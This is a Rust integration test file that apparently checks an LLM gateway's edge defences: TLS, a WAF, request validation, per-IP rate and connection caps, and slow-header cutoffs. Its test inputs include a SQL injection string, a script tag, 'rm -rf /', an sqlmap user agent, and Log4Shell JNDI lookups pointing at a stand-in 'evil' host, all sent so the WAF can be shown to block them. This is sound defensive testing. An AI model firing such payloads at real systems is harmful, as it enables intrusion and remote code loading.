//! Edge protections through real sockets: TLS, WAF, per-IP limits,
//! connection caps, slow-header timeouts, request validation.

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use fleet_common::gateway::{GatewayNode, NodeTable, RouteState};
use fleet_gateway::config::{AuthLockout, Circuit, Config, Edge, RequestLimits, Timeouts, Tls};
use fleet_gateway::keys::{KeyStore, new_key};
use fleet_gateway::waf::{WafConfig, WafMode};
use fleet_gateway::{App, public_router};
use fleet_mock_llm::{AppState as MockState, Args as MockArgs};
use serde_json::json;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

fn repo(path: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join(path)
}

fn waf_config() -> WafConfig {
    WafConfig {
        mode: WafMode::Block,
        rules: vec![
            repo("deploy/gateway/waf/fleet-engine.conf"),
            repo("third_party/coreruleset/crs-setup.conf.example"),
            repo("deploy/gateway/waf/fleet-before-crs.conf"),
            repo("third_party/coreruleset/rules/*.conf"),
        ],
    }
}

fn config(edge: Edge, tls: Option<Tls>, waf: Option<WafConfig>) -> Config {
    Config {
        listen: "127.0.0.1:0".parse().unwrap(),
        tls,
        admin_listen: "127.0.0.1:0".parse().unwrap(),
        admin_token_file: "unused".into(),
        keys_file: "unused".into(),
        backend_api_key_file: None,
        request_log: None,
        trust_loopback_forwarded_for: false,
        max_body_bytes: 64 * 1024,
        max_concurrent_requests: 128,
        max_attempts: 2,
        timeouts: Timeouts::default(),
        auth_lockout: AuthLockout::default(),
        circuit: Circuit::default(),
        edge,
        request_limits: RequestLimits::default(),
        waf,
        ..Config::default()
    }
}

struct Running {
    addr: SocketAddr,
    secret: String,
    _app: Arc<App>,
}

async fn start(config: Config) -> Running {
    let (entry, secret) = new_key("edge", 10_000, 10_000_000, 64, None);
    let app = App::new(
        config,
        KeyStore::from_entries(vec![entry]),
        None,
        "admin".into(),
    )
    .unwrap();
    // One mock backend so allowed requests can complete.
    let args = MockArgs {
        listen: "127.0.0.1:0".parse().unwrap(),
        model: "m".into(),
        api_key_file: None,
        ttft_ms: 5,
        tokens_per_second: 1000,
        default_max_tokens: 2,
        max_running: 16,
        node_id: "n".into(),
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let backend = listener.local_addr().unwrap();
    let mock = fleet_mock_llm::router(MockState::new(args, None));
    tokio::spawn(async move { axum::serve(listener, mock).await.unwrap() });
    app.nodes
        .update(NodeTable {
            version: 1,
            nodes: vec![GatewayNode {
                id: "n".into(),
                region: "r".into(),
                model: "m".into(),
                base_url: format!("http://{backend}"),
                state: RouteState::Ready,
            }],
        })
        .unwrap();
    let handle = axum_server::Handle::new();
    let serve_handle = handle.clone();
    let serve_app = app.clone();
    tokio::spawn(async move {
        fleet_gateway::edge::serve_public(serve_app.clone(), public_router(serve_app), serve_handle)
            .await
            .unwrap()
    });
    let addr = handle.listening().await.expect("listening");
    Running {
        addr,
        secret,
        _app: app,
    }
}

fn chat_body() -> serde_json::Value {
    json!({"model": "m", "messages": [{"role": "user", "content": "Refactor: SELECT * FROM t WHERE a='1' OR 1=1; <script>x()</script>; rm -rf /"}]})
}

#[tokio::test]
async fn tls_with_certificate_files() {
    let dir = std::env::temp_dir().join(format!("fleet-tls-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    let cert_pem = generated.cert.pem();
    std::fs::write(dir.join("cert.pem"), &cert_pem).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let running = start(config(
        Edge::default(),
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
        }),
        None,
    ))
    .await;
    let client = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(cert_pem.as_bytes()).unwrap())
        .resolve("localhost", running.addr)
        .build()
        .unwrap();
    let url = format!("https://localhost:{}", running.addr.port());
    let resp = client.get(format!("{url}/healthz")).send().await.unwrap();
    assert_eq!(resp.status(), 200);
    assert!(
        resp.headers()["strict-transport-security"]
            .to_str()
            .unwrap()
            .contains("max-age")
    );
    let resp = client
        .post(format!("{url}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200);
    // Plain HTTP on the TLS port is refused.
    assert!(
        reqwest::get(format!("http://{}/healthz", running.addr))
            .await
            .is_err()
    );
    std::fs::remove_dir_all(dir).unwrap();
}

#[tokio::test]
async fn waf_blocks_attacks_but_not_code_prompts() {
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let http = reqwest::Client::new();
    let base = format!("http://{}", running.addr);
    let resp = http
        .post(format!("{base}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(
        resp.status(),
        200,
        "code-heavy prompt must pass: {}",
        resp.text().await.unwrap()
    );

    let blocked = [
        http.get(format!("{base}/v1/models?id=1%27%20OR%20%271%27=%271"))
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("user-agent", "sqlmap/1.7")
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("x-api-version", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret),
        http.post(format!("{base}/v1/chat/completions"))
            .header("user-agent", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret)
            .json(&chat_body()),
    ];
    for request in blocked {
        let resp = request.send().await.unwrap();
        assert_eq!(resp.status(), 403);
        let body: serde_json::Value = resp.json().await.unwrap();
        assert_eq!(body["error"]["code"], "blocked");
    }
}

#[tokio::test]
async fn validation_rejects_malformed_requests() {
    let running = start(config(Edge::default(), None, None)).await;
    let http = reqwest::Client::new();
    let url = format!("http://{}/v1/chat/completions", running.addr);
    let form = http
        .post(&url)
        .bearer_auth(&running.secret)
        .header("content-type", "text/plain")
        .body("x");
    assert_eq!(form.send().await.unwrap().status(), 415);
    let query = http
        .post(format!("{url}?debug=1"))
        .bearer_auth(&running.secret)
        .json(&chat_body());
    assert_eq!(query.send().await.unwrap().status(), 400);
    let mut huge = chat_body();
    huge["max_tokens"] = json!(10_000_000);
    let resp = http
        .post(&url)
        .bearer_auth(&running.secret)
        .json(&huge)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 400);
    let body: serde_json::Value = resp.json().await.unwrap();
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("max_tokens")
    );
}

#[tokio::test]
async fn per_ip_request_budget() {
    let edge = Edge {
        requests_per_minute_per_ip: 3,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let url = format!("http://{}/healthz", running.addr);
    for _ in 0..3 {
        assert_eq!(reqwest::get(&url).await.unwrap().status(), 200);
    }
    let resp = reqwest::get(&url).await.unwrap();
    assert_eq!(resp.status(), 429);
    assert!(resp.headers().contains_key("retry-after"));
}

#[tokio::test]
async fn per_ip_connection_cap() {
    let edge = Edge {
        max_connections_per_ip: 2,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let _a = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let _b = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    tokio::time::sleep(Duration::from_millis(100)).await;
    let mut c = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    c.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n\r\n")
        .await
        .ok();
    let mut buf = [0u8; 64];
    let read = tokio::time::timeout(Duration::from_secs(2), c.read(&mut buf))
        .await
        .unwrap();
    assert!(
        matches!(read, Ok(0) | Err(_)),
        "third connection should be closed"
    );
}

#[tokio::test]
async fn slow_headers_are_cut_off() {
    let edge = Edge {
        header_read_timeout_ms: 300,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 256];
    let started = std::time::Instant::now();
    let read = tokio::time::timeout(Duration::from_secs(3), conn.read(&mut buf))
        .await
        .expect("server must close");
    assert!(started.elapsed() < Duration::from_secs(2));
    // hyper may answer 408 before closing; either way no request is served.
    let text = String::from_utf8_lossy(&buf[..read.unwrap_or(0)]).to_string();
    assert!(!text.contains("200 OK"), "{text}");
}

#[tokio::test]
async fn http2_clients_pass_the_waf() {
    // HTTP/2 carries the host in :authority, not a Host header; the WAF must
    // not mistake that for a host-less (suspicious) request.
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let stream = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let (mut sender, connection) = hyper::client::conn::http2::handshake(
        hyper_util::rt::TokioExecutor::new(),
        hyper_util::rt::TokioIo::new(stream),
    )
    .await
    .unwrap();
    tokio::spawn(connection);
    let request = |ua: &str| {
        hyper::Request::builder()
            .uri("http://llm.test/healthz")
            .header("user-agent", ua)
            .header("accept", "*/*")
            .body(http_body_util::Empty::<bytes::Bytes>::new())
            .unwrap()
    };
    let ok = sender.send_request(request("curl/8.5.0")).await.unwrap();
    assert_eq!(ok.version(), hyper::Version::HTTP_2);
    assert_eq!(ok.status(), 200);
    let attack = sender.send_request(request("sqlmap/1.7")).await.unwrap();
    assert_eq!(
        attack.status(),
        403,
        "attacks over HTTP/2 are still blocked"
    );
}
